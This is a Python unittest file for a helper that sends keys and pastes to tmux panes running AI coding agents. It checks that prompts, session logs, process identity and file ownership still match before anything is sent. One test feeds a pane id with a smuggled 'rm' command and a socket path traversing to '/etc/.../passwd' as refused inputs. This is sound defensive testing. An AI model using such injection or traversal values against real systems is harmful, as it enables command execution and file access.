        for index in range(len(self.PROMPT)):
            changed = list(self.PROMPT)
            changed[index] += "x"
            self.assertFalse(self.still_shown("\n".join(changed)), index)
        self.assertFalse(self.still_shown(self.screen_of().replace("$ make", "$ MAKE")))

    def test_a_prompts_rows_are_split_and_trimmed_as_on_the_mac(self):
        for end in ("\n", "\r\n", "\r"):
            self.assertTrue(self.still_shown(self.screen_of().replace("\n", end)), repr(end))
            self.assertTrue(self.still_shown(self.screen_of().replace("\n", " \t " + end)), repr(end))
        # Nothing else ends a row, or is one of the blanks at its end.
        for odd in ("\x0b", "\x0c", "\x85", "\u2028", "\xa0"):
            self.assertFalse(self.still_shown(self.screen_of().replace("$ make", "$ make" + odd)), repr(odd))
        self.assertTrue(self.still_shown(self.screen_of(above=["a\u2028  Run it?", ""]), once=["Run it?"]))
        # A space under a combining mark draws something.
        self.assertFalse(self.still_shown(self.screen_of().replace("$ make", "$ make \u0301")))

    def test_a_prompts_rows_are_compared_scalar_for_scalar(self):
        self.assertTrue(self.still_shown("$ caf\u00e9", rows=["$ caf\u00e9"]))
        self.assertFalse(self.still_shown("$ cafe\u0301", rows=["$ caf\u00e9"]))

    def test_a_forbidden_row_directly_above_a_prompt_sends_nothing(self):
        boxed = ["|", "Subagent"]
        self.assertTrue(self.still_shown(self.screen_of(), not_above=boxed))
        self.assertTrue(self.still_shown(self.screen_of(above=["  | far up", "plain"]), not_above=boxed))
        self.assertFalse(self.still_shown(self.screen_of(above=["", "  | Subagent asks"]), not_above=boxed))
        self.assertFalse(self.still_shown(self.screen_of(above=["", "Subagent asks"]), not_above=boxed))
        self.assertTrue(self.still_shown(self.screen_of(above=[]), not_above=boxed))

    def test_a_second_title_anywhere_sends_nothing(self):
        titles = ["Run it?", "Send it?"]
        self.assertTrue(self.still_shown(self.screen_of(), once=titles))
        self.assertFalse(self.still_shown(self.screen_of(above=["Run it?", ""]), once=titles))
        self.assertFalse(self.still_shown(self.screen_of(above=["    Send it? now", ""]), once=titles))
        self.assertTrue(self.still_shown(self.screen_of(above=["never Run it?", ""]), once=titles))
        # Leading spaces are left aside, and nothing else is.
        self.assertTrue(self.still_shown(self.screen_of(above=["\tRun it?", ""]), once=titles))
        # A title the prompt itself does not carry proves nothing.
        self.assertFalse(self.still_shown(self.screen_of(), once=["Send it?"]))

    def test_a_prompt_as_tall_as_its_pane_fits(self):
        # A new file's gate draws its content in full, and with three
        # openings of which one row may have one.
        rows = ["Create file", "\u2500" * 292] + ["  %d  +  line" % n for n in range(400)] + ["  \u2191/\u2193 Navigate"]
        self.assertTrue(self.still_shown(self.screen_of(prompt=rows), rows=rows, not_above=["(", "\u2517"],
                                         once=["Create file", "\u2503", "main \u203a "]))
        most = ["x" * helper.PROMPT_MAX_ROW] * helper.PROMPT_MAX_ROWS
        openings = ["x"] * helper.PROMPT_MAX_OPENINGS
        self.assertTrue(helper.valid_expect([{"prompt": {"rows": most, "not_above": openings, "once": openings}}]))

    def test_a_malformed_prompt_is_bad_keys(self):
        good = {"rows": self.PROMPT, "not_above": [], "once": []}
        for changes in ({"rows": []}, {"rows": "\n".join(self.PROMPT)}, {"rows": None}, {"rows": [3]},
                        # Rows that no screen can end in as they are.
                        {"rows": self.PROMPT + [""]}, {"rows": ["a", "b "]}, {"rows": ["a\t"]}, {"rows": ["a\nb"]},
                        {"rows": ["a\rb"]}, {"rows": ["x" * (helper.PROMPT_MAX_ROW + 1)]},
                        {"rows": ["x"] * (helper.PROMPT_MAX_ROWS + 1)},
                        {"not_above": [""]}, {"not_above": "|"}, {"not_above": [None]}, {"not_above": ["a\nb"]},
                        {"once": [""]}, {"once": "Run it?"}, {"once": [3]}, {"once": None},
                        {"once": ["x"] * (helper.PROMPT_MAX_OPENINGS + 1)},
                        {"not_above": ["x" * (helper.PROMPT_MAX_ROW + 1)]},
                        {"keys": ["y"]}):
            rec = TmuxRecorder(screen=self.screen_of())
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                             "expect": [{"prompt": dict(good, **changes)}]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, str(changes)[:80])
            self.assertEqual(rec.sent(), [])
        # One that leaves out a part of the check says so.
        for bad in ({"prompt": {"rows": self.PROMPT}}, {"prompt": {"rows": self.PROMPT, "once": []}},
                    {"prompt": self.PROMPT}, {"prompt": good, "once": "x"}):
            rec = TmuxRecorder(screen=self.screen_of())
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"], "expect": [bad]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, str(bad)[:80])
            self.assertEqual(rec.sent(), [])

    def test_a_prompt_that_cannot_be_read_again_sends_nothing(self):
        rec = TmuxRecorder(screen=self.screen_of(), capture_code=1)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["y"], "expect": [
            {"prompt": {"rows": self.PROMPT, "not_above": [], "once": []}}]}, rec)
        self.assertEqual(out, {"sent": False, "reason": "capture failed"})
        self.assertEqual(rec.sent(), [])

    # find_013mZoTuEEMuZ97c2Q2bJSmf: a reply's Enter goes only while the
    # screen shows no selector or permission dialog, apart from the reply's
    # own lines, by TerminalFocuser.showsSelector's rule.
    def press_enter(self, screen, typed="rebase first"):
        rec = TmuxRecorder(screen=screen)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                         "expect": [{"no_selector": {"typed": typed}}]}, rec)
        return out, rec.sent()

    def test_reply_enter_into_a_composer_presses(self):
        for screen, typed in (("> rebase first", "rebase first"),
                              ("Steps:\n1. build\n2. test\n> rebase first", "rebase first"),
                              ("> 1. rebase first", "1. rebase first"),
                              ("  \u2502 > 2. dev  \u2502", "2. dev")):
            out, sent = self.press_enter(screen, typed)
            self.assertEqual(out, {"sent": True}, screen)
            self.assertEqual(len(sent), 1, screen)

    def test_reply_enter_into_a_selector_sends_nothing(self):
        for screen in ("Allow?\n\u276f 1. Yes\n  2. No",
                       "Run it?\n> 1. Approve once\n  2. Reject",
                       "  \u2503  2 (\u25cf) Yes, proceed\n  \u2503  3 (\u25cb) No, reject",
                       "Pick\n  1. main\n  2. dev\n\n  \u2191/\u2193 Navigate \u00b7 enter Select",
                       "\u2191/\u2193 select"):
            out, sent = self.press_enter(screen)
            self.assertEqual(out, {"sent": False, "reason": "changed"}, screen)
            self.assertEqual(sent, [], screen)

    def test_malformed_no_selector_is_bad_keys(self):
        for bad in ({"no_selector": {"typed": 3}}, {"no_selector": {}},
                    {"no_selector": {"typed": "x", "more": 1}}, {"no_selector": "x"},
                    {"no_selector": {"typed": "x"}, "once": "x"}):
            rec = TmuxRecorder(screen="x")
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                             "expect": [bad]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, bad)
            self.assertEqual(rec.sent(), [])

    def test_malformed_expect_once_is_bad_keys(self):
        for bad in ({"once": 3}, {"once": ""}, {"once": "x", "more": 1}, {"twice": "x"}, {}, 3):
            rec = TmuxRecorder(screen="x")
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                             "expect": [bad]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, bad)
            self.assertEqual(rec.sent(), [])

    # A Grok press is bound to the request the Mac read through its
    # events.jsonl: every Grok gate draws the same options with the cursor
    # in the same place, so the screen alone cannot say which call it is for.
    GROK_SCREEN = "  2 (●) Yes, proceed\n  3 (○) No, reject"
    GROK_PROMPT = ('{"ts":"t","type":"phase_changed","phase":"permission_prompt"}\n'
                   '{"ts":"t","type":"permission_requested","tool_name":"run_terminal_command"}\n')

    def grok_events(self, text=GROK_PROMPT, shipped=True):
        return self.state_file((".grok", "sessions", "cwd", "sess", "events.jsonl"), text, shipped)

    def state_file(self, parts, text, shipped=True):
        """A file in a home, as this process has shipped it or not, and its size."""
        home = os.path.join(self.root, "home")
        path = os.path.join(home, *parts)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)
        homes = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": home})
        homes.start()
        self.addCleanup(homes.stop)
        record = helper.Shipped(len(text), 0, 0, len(text) - 1)
        table = mock.patch.dict(helper.SHIPPED, {path: record} if shipped else {}, clear=True)
        table.start()
        self.addCleanup(table.stop)
        return path, len(text)

    def grok_keys(self, path, size, rec):
        return self.call({"cmd": "keys", "pane": self.pane, "keys": ["DOWN", "\n"],
                          "expect": ["No, reject", {"once": "2 (●) Yes, proceed"},
                                     {"grok_events": {"path": path, "size": size}}]}, rec)

    def test_grok_events_unchanged_presses(self):
        path, size = self.grok_events()
        rec = TmuxRecorder(screen=self.GROK_SCREEN)
        self.assertEqual(self.grok_keys(path, size, rec), {"sent": True})
        self.assertEqual(len(rec.sent()), 2)

    def test_grok_events_ignore_unrelated_records(self):
        path, size = self.grok_events()
        with open(path, "a") as handle:
            handle.write('{"ts":"t","type":"tool_started","tool_name":"read_file"}\n')
        rec = TmuxRecorder(screen=self.GROK_SCREEN)
        self.assertEqual(self.grok_keys(path, size, rec), {"sent": True})

    def test_grok_events_another_prompt_since_sends_nothing(self):
        # The prompt the row showed was answered at the terminal and Grok
        # gated another call. The selector reads exactly as it did.
        path, size = self.grok_events()
        with open(path, "a") as handle:
            handle.write('{"ts":"t","type":"permission_resolved","decision":"allow"}\n'
                         '{"ts":"t","type":"phase_changed","phase":"working"}\n'
                         + self.GROK_PROMPT)
        rec = TmuxRecorder(screen=self.GROK_SCREEN)
        self.assertEqual(self.grok_keys(path, size, rec), {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_grok_events_that_cannot_be_vouched_for_send_nothing(self):
        cases = (
            # Shrunk: not the file the Mac read.
            ("", lambda path, size: (path, size + 1)),
            # A record still being written, or one that does not parse.
            ('{"ts":"t","type":"perm', None),
            ('not json\n', None),
            ('["a list"]\n', None),
            ('{"ts":"t"}\n', None),
        )
        for appended, adjust in cases:
            with self.subTest(appended=appended):
                self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp"))
                self.addCleanup(shutil.rmtree, self.root, True)
                path, size = self.grok_events()
                with open(path, "a") as handle:
                    handle.write(appended)
                if adjust is not None:
                    path, size = adjust(path, size)
                rec = TmuxRecorder(screen=self.GROK_SCREEN)
                self.assertEqual(self.grok_keys(path, size, rec),
                                 {"sent": False, "reason": "changed"})
                self.assertEqual(rec.sent(), [])

    def test_grok_events_of_another_users_home_send_nothing(self):
        # find_01VwSKitV3e16TMbqcPnNtMP: the keys go to a pid in a pane and
        # the anchor names a file, and nothing tied the two together. A row
        # carried with a stale pid could aim at another user's agent while
        # its anchor, in its own home, stayed quiet. The anchored home must
        # belong to the user whose server the keys go to.
        path, size = self.grok_events()
        someone = os.geteuid() + 1
        # The file itself is readable either way; only its owner differs.
        with mock.patch.object(helper, "cross_user", return_value=None):
            with mock.patch.object(helper, "home_owner",
                                   return_value=("someone", someone, someone)):
                rec = TmuxRecorder(screen=self.GROK_SCREEN)
                self.assertEqual(self.grok_keys(path, size, rec),
                                 {"sent": False, "reason": "changed"})
            self.assertEqual(rec.sent(), [])
            me = os.geteuid()
            with mock.patch.object(helper, "home_owner", return_value=("me", me, me)):
                rec = TmuxRecorder(screen=self.GROK_SCREEN)
                self.assertEqual(self.grok_keys(path, size, rec), {"sent": True})

    def test_grok_events_only_for_a_shipped_grok_events_file(self):
        path, size = self.grok_events(shipped=False)
        rec = TmuxRecorder(screen=self.GROK_SCREEN)
        self.assertEqual(self.grok_keys(path, size, rec), {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

        # Shipped, but not a Grok session's events.jsonl.
        other = os.path.join(self.root, "home", "notes.jsonl")
        with open(other, "w") as handle:
            handle.write(self.GROK_PROMPT)
        helper.SHIPPED[other] = helper.Shipped(1, 0, 0, 0)
        rec = TmuxRecorder(screen=self.GROK_SCREEN)
        self.assertEqual(self.grok_keys(other, len(self.GROK_PROMPT), rec),
                         {"sent": False, "reason": "changed"})
        self.assertEqual(rec.sent(), [])

    def test_malformed_grok_events_is_bad_keys(self):
        for bad in ({"grok_events": {"path": 3, "size": 0}},
                    {"grok_events": {"path": "", "size": 0}},
                    {"grok_events": {"path": "/x/events.jsonl", "size": -1}},
                    {"grok_events": {"path": "/x/events.jsonl", "size": True}},
                    {"grok_events": {"path": "/x/events.jsonl", "size": 0, "more": 1}},
                    {"grok_events": "/x/events.jsonl"},
                    {"grok_events": {"path": "/x/events.jsonl", "size": 0}, "once": "x"}):
            rec = TmuxRecorder(screen="x")
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                             "expect": [bad]}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, bad)
            self.assertEqual(rec.sent(), [])

    # Codex draws neither the folder a command runs in nor a tab in it, so
    # its next prompt can look just like the one the Mac read. It writes down
    # what the call before came to, and the next call, before it asks about
    # that, and nothing while it only waits.
    CODEX_SCREEN = "  $ make\n\n\u203a 1. Yes, proceed (y)\n\n  Press enter to confirm or esc to cancel"
    CODEX_ROLLOUT = (".codex", "sessions", "2026", "08", "01", "rollout-2026-08-01T10-00-00-x.jsonl")
    CODEX_CALL = '{"type":"response_item","payload":{"type":"function_call","call_id":"call_1"}}\n'

    def codex_keys(self, path, size, screen=CODEX_SCREEN):
        """Whether `y` goes, and that nothing does otherwise."""
        rec = TmuxRecorder(screen=screen)
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["y"], "expect": [
            {"prompt": {"rows": self.CODEX_SCREEN.split("\n"), "not_above": [], "once": []}},
            {"codex_rollout": {"path": path, "size": size}}]}, rec)
        self.assertEqual(out, {"sent": True} if rec.sent() else {"sent": False, "reason": "changed"})
        self.assertEqual(len(rec.sent()), 1 if out["sent"] else 0)
        return out["sent"]

    def test_a_codex_rollout_as_it_was_read_presses(self):
        path, size = self.state_file(self.CODEX_ROLLOUT, self.CODEX_CALL)
        self.assertTrue(self.codex_keys(path, size))
        # It says nothing of the screen, which is held to the prompt as ever.
        self.assertFalse(self.codex_keys(path, size, screen="u@devbox:~/proj$ "))

    def test_a_codex_rollout_written_to_since_sends_nothing(self):
        for written in ('{"type":"response_item","payload":{"type":"function_call_output","call_id":"call_1"}}\n',
                        # Whatever it is, and however much of it is there.
                        '{"type":"event_msg","payload":{"type":"token_count"}}\n', '{"type":"resp', "\n"):
            path, size = self.state_file(self.CODEX_ROLLOUT, self.CODEX_CALL + written)
            self.assertFalse(self.codex_keys(path, len(self.CODEX_CALL)), written)
            self.assertTrue(self.codex_keys(path, size), written)
            # Shorter, so not the file the Mac read.
            self.assertFalse(self.codex_keys(path, size + 1), written)
        os.remove(path)
        self.assertFalse(self.codex_keys(path, size))

    def test_a_codex_rollout_of_another_users_home_sends_nothing(self):
        path, size = self.state_file(self.CODEX_ROLLOUT, self.CODEX_CALL)
        me = os.geteuid()
        with mock.patch.object(helper, "cross_user", return_value=None):
            for uid, sent in ((me + 1, False), (None, False), (me, True)):
                with mock.patch.object(helper, "home_owner", return_value=("someone", uid, uid)):
                    self.assertEqual(self.codex_keys(path, size), sent)

    def test_only_a_shipped_codex_rollout_is_one(self):
        path, size = self.state_file(self.CODEX_ROLLOUT, self.CODEX_CALL, shipped=False)
        self.assertFalse(self.codex_keys(path, size))
        for parts in ((".codex", "sessions", "notes.jsonl"), (".codex", "sessions", "rollout-x.json"),
                      (".codex", "rollout-x.jsonl"), ("sessions", "rollout-x.jsonl"),
                      (".grok", "sessions", "cwd", "sess", "events.jsonl")):
            path, size = self.state_file(parts, self.CODEX_CALL)
            self.assertFalse(self.codex_keys(path, size), parts)
        # Nor is one in another user's home that a link there leads out of.
        path, size = self.state_file(self.CODEX_ROLLOUT, self.CODEX_CALL)
        with mock.patch.object(helper, "cross_user", return_value=os.geteuid()):
            self.assertTrue(self.codex_keys(path, size))
            os.rename(path, os.path.join(self.root, "elsewhere"))
            os.symlink(os.path.join(self.root, "elsewhere"), path)
            self.assertFalse(self.codex_keys(path, size))

    def test_a_malformed_codex_rollout_is_bad_keys(self):
        good = {"path": "/x/rollout-x.jsonl", "size": 0}
        self.assertTrue(helper.valid_expect([{"codex_rollout": good}]))
        for bad in ({"path": 3, "size": 0}, {"path": "", "size": 0}, dict(good, size=-1), dict(good, size=True),
                    dict(good, size=1.0), dict(good, more=1), {"path": "/x"}, "/x", None):
            self.assertFalse(helper.valid_expect([{"codex_rollout": bad}]), bad)
        self.assertFalse(helper.valid_expect([{"codex_rollout": good, "once": "x"}]))

    def test_expect_more_needs_the_count_to_rise(self):
        # "ok" was on screen twice before the paste. Twice is not enough.
        for screen, sent in (("ok\n> ok", False), ("ok\n> x", False), ("ok\nok\n> ok", True)):
            rec = TmuxRecorder(screen=screen)
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                             "expect_more": [{"text": "ok", "before": 2}]}, rec)
            expected = {"sent": True} if sent else {"sent": False, "reason": "changed"}
            self.assertEqual(out, expected, screen)
            self.assertEqual(len(rec.sent()), 1 if sent else 0, screen)

    def test_expect_more_counts_without_overlap(self):
        # "aa" occurs once in "aaa" as python counts it, not twice.
        rec = TmuxRecorder(screen="aaa")
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                         "expect_more": [{"text": "aa", "before": 1}]}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})

    def test_expect_more_works_beside_expect_and_target(self):
        rec = self.target_recorder()
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                         "expect": ["Approve once"], "pid": 700, "comm": "claude",
                         "expect_more": [{"text": "Approve", "before": 0}]}, rec)
        self.assertEqual(out, {"sent": True})
        rec = self.target_recorder()
        out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                         "expect": ["Missing"], "pid": 700, "comm": "claude",
                         "expect_more": [{"text": "Approve", "before": 0}]}, rec)
        self.assertEqual(out, {"sent": False, "reason": "changed"})

    def test_malformed_expect_more_is_bad_keys(self):
        for bad in ("ok", {"text": "ok", "before": 0}, [{"text": "ok"}], [{"before": 0}],
                    [{"text": 3, "before": 0}], [{"text": "ok", "before": "0"}],
                    [{"text": "ok", "before": True}], [{"text": "ok", "before": -1}],
                    [{"text": "", "before": 0}], ["ok"]):
            rec = TmuxRecorder(screen="ok ok ok")
            out = self.call({"cmd": "keys", "pane": self.pane, "keys": ["\n"],
                             "expect_more": bad}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad keys"}, bad)
            self.assertEqual(rec.sent(), [], bad)

    def test_paste_brackets_itself_and_never_sends_enter(self):
        # The local reply's form, verified live on every tool: the markers
        # are sent whatever mode the app is in, and -r keeps LF as LF where
        # plain paste-buffer would turn each one into a CR, an Enter.
        rec = TmuxRecorder()
        with mock.patch.object(helper, "paste_buffer_name", return_value="swarmbar-1-ab"):
            out = self.call({"cmd": "paste", "pane": self.pane, "text": "hi\nthere"}, rec)
        self.assertEqual(out, {"sent": True})
        base = ["tmux", "-S", self.sock]
        self.assertEqual(rec.calls, [
            base + ["load-buffer", "-b", "swarmbar-1-ab", "-"],
            base + ["send-keys", "-t", "%3", "-H", "1b", "5b", "32", "30", "30", "7e"],
            base + ["paste-buffer", "-r", "-d", "-b", "swarmbar-1-ab", "-t", "%3"],
            base + ["send-keys", "-t", "%3", "-H", "1b", "5b", "32", "30", "31", "7e"],
        ])
        self.assertEqual(rec.inputs[0], b"hi\nthere")
        self.assertFalse(any("Enter" in c or "-p" in c for c in rec.calls))

    def paste_failing(self, *steps):
        """A paste whose tmux calls for the named steps exit 1. A step is
        "load-buffer", "paste-buffer", "delete-buffer", or "200"/"201" for
        the markers."""
        def fails(argv):
            if "send-keys" in argv:
                return {"30": "200", "31": "201"}[argv[-2]] in steps
            return any(step in argv for step in steps)
        rec = TmuxRecorder(fail_when=fails)
        with mock.patch.object(helper, "paste_buffer_name", return_value="swarmbar-1-ab"):
            out = self.call({"cmd": "paste", "pane": self.pane, "text": "hi"}, rec)
        return out, rec

    def tail(self, rec, count):
        return [c[3:] for c in rec.calls[-count:]]

    DELETE = ["delete-buffer", "-b", "swarmbar-1-ab"]
    CLOSE = ["send-keys", "-t", "%3", "-H", "1b", "5b", "32", "30", "31", "7e"]

    def test_failed_load_is_its_own_reason_and_sends_nothing_else(self):
        # Nothing reached the pane, which the Mac reports as nothing sent.
        out, rec = self.paste_failing("load-buffer")
        self.assertEqual(out, {"sent": False, "reason": "load failed"})
        self.assertEqual(len(rec.calls), 1)

    def test_failed_opening_marker_drops_the_buffer_only(self):
        out, rec = self.paste_failing("200")
        self.assertEqual(out, {"sent": False, "reason": "send failed"})
        self.assertEqual(len(rec.calls), 3)
        self.assertEqual(self.tail(rec, 1), [self.DELETE])
        self.assertFalse(any("paste-buffer" in c for c in rec.calls))

    def test_failed_paste_still_closes_the_bracket(self):
        # ESC[200~ went out, so ESC[201~ follows even when the paste fails,
        # or the pane is left in paste mode. Its own failure changes nothing,
        # and nor does a failed cleanup.
        for steps in (("paste-buffer",), ("paste-buffer", "201"),
                      ("paste-buffer", "201", "delete-buffer")):
            out, rec = self.paste_failing(*steps)
            self.assertEqual(out, {"sent": False, "reason": "send failed"}, steps)
            self.assertEqual(len(rec.calls), 5, steps)
            self.assertEqual(self.tail(rec, 2), [self.CLOSE, self.DELETE], steps)

    def test_failed_closing_marker_reports_send_failed(self):
        out, rec = self.paste_failing("201")
        self.assertEqual(out, {"sent": False, "reason": "send failed"})
        self.assertEqual(len(rec.calls), 5)
        self.assertEqual(self.tail(rec, 1), [self.DELETE])

    def test_paste_buffer_names_are_per_request(self):
        first, second = helper.paste_buffer_name(), helper.paste_buffer_name()
        self.assertNotEqual(first, second)
        self.assertTrue(re.match(r"^swarmbar-%d-[0-9a-f]{32}$" % os.getpid(), first), first)

    def test_paste_sent_when_target_still_matches(self):
        rec = self.target_recorder()
        out = self.call({"cmd": "paste", "pane": self.pane, "text": "hi",
                         "pid": 700, "comm": "claude"}, rec)
        self.assertEqual(out, {"sent": True})
        self.assertTrue(any("paste-buffer" in c for c in rec.calls))

    def test_paste_not_sent_when_target_changed(self):
        # The pid is gone, is another agent, or has left the pane, and so is
        # a failed ps: nothing is loaded or pasted.
        mine = PS_SAMPLE.replace(" 1000 ", " %d " % os.geteuid())
        for extra, pane_line, ps in (({"pid": 999, "comm": "claude"}, "%3 610\n", mine),
                                     ({"pid": 700, "comm": "codex"}, "%3 610\n", mine),
                                     ({"pid": 700, "comm": "claude"}, "%4 610\n", mine),
                                     # Still in the pane, but another user's agent.
                                     ({"pid": 700, "comm": "claude"}, "%3 610\n", PS_SAMPLE),
                                     ({"pid": 700, "comm": "claude"}, "%3 610\n", "")):
            request = {"cmd": "paste", "pane": self.pane, "text": "hi"}
            request.update(extra)
            rec = self.target_recorder(ps=ps, pane_line=pane_line)
            self.assertEqual(self.call(request, rec), {"sent": False, "reason": "changed"}, extra)
            self.assertFalse(any("load-buffer" in c or "paste-buffer" in c for c in rec.calls), extra)

    def test_paste_target_args_must_come_together(self):
        for extra in ({"pid": 700}, {"comm": "claude"}, {"pid": "700", "comm": "claude"},
                      {"pid": True, "comm": "claude"}, {"pid": 700, "comm": 3}):
            request = {"cmd": "paste", "pane": self.pane, "text": "hi"}
            request.update(extra)
            rec = self.target_recorder()
            self.assertEqual(self.call(request, rec), {"ok": False, "error": "bad target"}, extra)
            self.assertFalse(any("load-buffer" in c or "paste-buffer" in c for c in rec.calls), extra)

    def test_paste_strips_control_characters(self):
        rec = TmuxRecorder()
        self.call({"cmd": "paste", "pane": self.pane,
                   "text": "a\x1b[201~b\tc\nd\x00\x7fe"}, rec)
        self.assertEqual(rec.inputs[0], b"a[201~b\tc\nde")

    def test_bad_pane_refused(self):
        bad = [
            {"socket": self.sock, "id": "3"},
            {"socket": self.sock, "id": "%3; rm"},
            {"socket": "/tmp/other/default", "id": "%3"},
            {"socket": "tmux-1000/default", "id": "%3"},
            {"socket": "/etc/tmux-x/../passwd", "id": "%3"},
            None, "x", {},
        ]
        for pane in bad:
            rec = TmuxRecorder()
            out = self.call({"cmd": "keys", "pane": pane, "keys": ["1"], "expect": []}, rec)
            self.assertEqual(out, {"ok": False, "error": "bad pane"}, pane)
            self.assertEqual(rec.calls, [])

    def test_real_socket_accepted_and_resolved_path_used(self):
        # The root may be written through its link (/tmp is /private/tmp on
        # macOS); the path run is the resolved one.
        alias_root = os.path.join(tempfile.mkdtemp(dir="/tmp"), "r")
        self.addCleanup(shutil.rmtree, os.path.dirname(alias_root), True)
        os.symlink(self.root, alias_root)
        rec = TmuxRecorder()
        with mock.patch.dict(os.environ, {"TMUX_TMPDIR": alias_root}):
            out = self.call({"cmd": "keys",
                             "pane": {"socket": os.path.join(alias_root, "tmux-1", "default"),
                                      "id": "%3"},
                             "keys": ["UP"], "expect": []}, rec)
        self.assertEqual(out, {"sent": True})
        self.assertEqual(rec.calls[0][2], self.sock)

    def test_a_linked_socket_is_refused(self):
        # tmux_sockets never reports one, so a pane naming one did not come
        # from a snapshot.
        link = os.path.join(self.root, "tmux-1", "alias")
        os.symlink(self.sock, link)
        self.assertIsNone(helper.valid_pane({"socket": link, "id": "%3"}))

    def test_a_tmux_entry_that_is_a_link_is_refused(self):
        # Whoever owns a tmux-* entry in /tmp can swap it for a link to
        # another user's directory, root's included, at any moment. Read
        # through the link, that owner's uid would be the one a client runs
        # as while tmux connects to whatever the entry names by then.
        swapped = os.path.join(self.root, "tmux-2")
        os.symlink(os.path.join(self.root, "tmux-1"), swapped)
        rec = TmuxRecorder()
        out = self.call({"cmd": "capture", "pane": {"socket": os.path.join(swapped, "default"),
                                                    "id": "%3"}}, rec)
        self.assertEqual(out, {"ok": False, "error": "bad pane"})
        self.assertEqual(rec.calls, [])

    def test_the_client_runs_as_the_owner_of_the_entry_as_found(self):
        real_lstat = os.lstat
        directory = os.path.join(self.root, "tmux-1")

        def owned_by(uid):
            def fake(path, *args, **kwargs):
                info = real_lstat(path, *args, **kwargs)
                return os.stat_result((info.st_mode, info.st_ino, info.st_dev, info.st_nlink,
                                       uid, info.st_gid, info.st_size, 0, 0, 0))
            return fake
        with mock.patch.object(helper.os, "lstat", owned_by(4242)), \
                mock.patch.object(helper.os, "stat", owned_by(0)):
            pane = helper.valid_pane(self.pane)
        self.assertEqual(pane["uid"], 4242)
        self.assertEqual(os.path.dirname(pane["socket"]), directory)

    def test_non_socket_file_refused(self):
        plain = os.path.join(self.root, "tmux-1", "plain")
        open(plain, "w").close()
        self.assertIsNone(helper.valid_pane({"socket": plain, "id": "%1"}))

    def test_owner_mismatch_refused(self):
        real_lstat = os.lstat
        directory = os.path.join(self.root, "tmux-1")

        def fake(path, *args, **kwargs):
            info = real_lstat(path, *args, **kwargs)
            if path == directory:
                return os.stat_result((info.st_mode, info.st_ino, info.st_dev,
                                       info.st_nlink, info.st_uid + 1, info.st_gid,
                                       info.st_size, 0, 0, 0))
            return info
        with mock.patch.object(helper.os, "lstat", fake):
            self.assertIsNone(helper.valid_pane(self.pane))
        self.assertIsNotNone(helper.valid_pane(self.pane))

    def test_symlink_escaping_tmux_dir_refused(self):
        os.makedirs(os.path.join(self.root, "elsewhere"))
        link = os.path.join(self.root, "tmux-1", "sock")
        os.symlink(os.path.join(self.root, "elsewhere", "sock"), link)
        self.assertIsNone(helper.valid_pane({"socket": link, "id": "%1"}))

    def test_main_dispatch_echoes_id_on_bad_pane(self):
        out = io.StringIO()
        req = json.dumps({"cmd": "paste", "id": 9, "pane": {"socket": "/x", "id": "%1"},
                          "text": "a"}) + "\n"
        helper.main(stdin=io.StringIO(req), stdout=out)
        self.assertEqual(json.loads(out.getvalue()),
                         {"ok": False, "error": "bad pane", "id": 9})



class PaneInputTests(unittest.TestCase):
    """What is pressed goes to whatever the pane's terminal hands it to,
    and two agents can live in one pane: one suspended with another started
    after it, or one started by the other. A row's keys then answered the
    other's prompt, whose command nobody had looked at."""

    ME = os.geteuid()
    SOCKET = "/tmp/tmux-x/default"
    # The shell the pane runs, and one agent in front of it.
    SHELL = "  610 500 %d a pts/2 bash -bash\n" % ME

    def agent(self, pid, name, args=None, ppid=610):
        return "  %d %d %d a pts/2 %s %s\n" % (pid, ppid, self.ME, name, args or name)

    def press(self, table, facts=None, target=(700, "codex"), started=None, pane="%3 610\n"):
        """Whether keys, and a reply, go to `target`: the same for both, and
        on both systems, or this fails."""
        table, answers = self.SHELL + table, []
        for system, patched in on_each_system(FakeTable(table, facts)):
            for request in ({"cmd": "keys", "keys": ["y"], "expect": []}, {"cmd": "paste", "text": "hi"}):
                recorder = TmuxRecorder(ps=table, panes={self.SOCKET: pane}, facts=facts)
                with self.subTest(system=system, cmd=request["cmd"]), patched, \
                        mock.patch.object(helper, "run_command", recorder), \
                        mock.patch.object(helper, "valid_pane", return_value={
                            "socket": self.SOCKET, "id": "%3", "uid": self.ME}), \
                        mock.patch.object(helper, "tmux_socket", return_value=[(self.SOCKET, self.ME)]), \
                        mock.patch.object(helper, "process_started_at", (started or {}).get):
                    answer = helper.handle_tmux(dict(request, pane={}, pid=target[0], comm=target[1]))
                    typed = [c for c in recorder.calls if set(c) & {"send-keys", "load-buffer", "paste-buffer"}]
                    if answer != {"sent": True}:
                        self.assertEqual(answer, {"sent": False, "reason": "changed"})
                        self.assertEqual(typed, [])
                    answers.append(answer["sent"])
        self.assertEqual(len(set(answers)), 1, answers)
        return answers[0]

    def test_the_only_agent_in_front_takes_its_keys(self):
        self.assertTrue(self.press(self.agent(700, "codex")))
        # With the servers it runs, which share its group and terminal.
        servers = ("  710 700 %d a pts/2 node npm exec some-mcp-server\n"
                   "  711 710 %d a pts/2 node node /x/.bin/some-mcp-server claude\n" % (self.ME, self.ME))
